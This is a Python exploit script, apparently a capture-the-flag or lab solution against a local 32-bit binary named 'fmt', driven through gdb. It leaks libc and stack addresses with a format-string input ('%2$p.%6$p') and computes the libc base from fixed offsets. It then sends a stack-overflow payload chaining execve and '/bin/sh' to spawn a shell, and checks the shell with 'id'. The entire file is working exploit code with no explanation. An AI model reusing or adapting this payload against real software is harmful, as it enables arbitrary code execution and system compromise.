#!/usr/bin/env python3
import os, pty, subprocess, re, time, select, sys

STDIN_OFF=0x2365a0; EXECVE_OFF=0xea300; BINSH_OFF=0x1cb167
RET=0x804901f

def rd(fd,t=0.7):
    out=b''; end=time.time()+t
    while time.time()<end:
        r,_,_=select.select([fd],[],[],0.05)
        if r:
            try: d=os.read(fd,8192)
            except OSError: break
            if not d: break
            out+=d
    return out

m,s=pty.openpty()
p=subprocess.Popen(['gdb','-q','./fmt'],stdin=s,stdout=s,stderr=s,close_fds=True)
os.close(s)
rd(m,1.0)
cmds=b'set pagination off\nset confirm off\nb *0x80491fc\nrun\n'
os.write(m,cmds); o=rd(m,1.2)
print('START>>>',o[-500:])
os.write(m,b'%2$p.%6$p\n'); o=rd(m,1.2)
print('LEAK>>>',o[-500:])
nums=re.findall(rb'0x[0-9a-fA-F]+',o)
print('nums',nums)
os.write(m,b'p/x $ebp-0x6c\np/x $ebp\n'); o=rd(m,1.0)
print('REGS>>>',o[-500:])
# parse BUF from output "$1 = 0x..."
mm=re.findall(rb'\$1 = (0x[0-9a-fA-F]+)',o)
print('buf', mm)
os.write(m,b'continue\n'); rd(m,0.5)
leak2=int(nums[0],16); leak6=int(nums[1],16)
base=leak2-STDIN_OFF; execve=base+EXECVE_OFF; binsh=base+BINSH_OFF
bufa=int(mm[0],16) if mm else leak6-0x5c
ARGV_OFF=200; argv=bufa+ARGV_OFF
print('base=%#x execve=%#x binsh=%#x bufa=%#x argv=%#x (leak6-0x5c=%#x)'%(base,execve,binsh,bufa,argv,leak6-0x5c))
pl=b'A'*112
pl+=execve.to_bytes(4,'little')+RET.to_bytes(4,'little')
pl+=binsh.to_bytes(4,'little')+argv.to_bytes(4,'little')+(0).to_bytes(4,'little')
pl+=b'B'*(ARGV_OFF-len(pl))
pl+=binsh.to_bytes(4,'little')+(0).to_bytes(4,'little')
pl+=b'\n'
os.write(m,pl); o=rd(m,1.0)
print('AFTER_PAYLOAD>>>',o[-800:])
os.write(m,b'id\n'); o=rd(m,1.5)
print('ID>>>',o[-800:])
os.write(m,b'echo M12345\n'); o=rd(m,1.5)
print('MARK>>>',o[-800:])
try:p.kill()
except:pass
os.close(m)
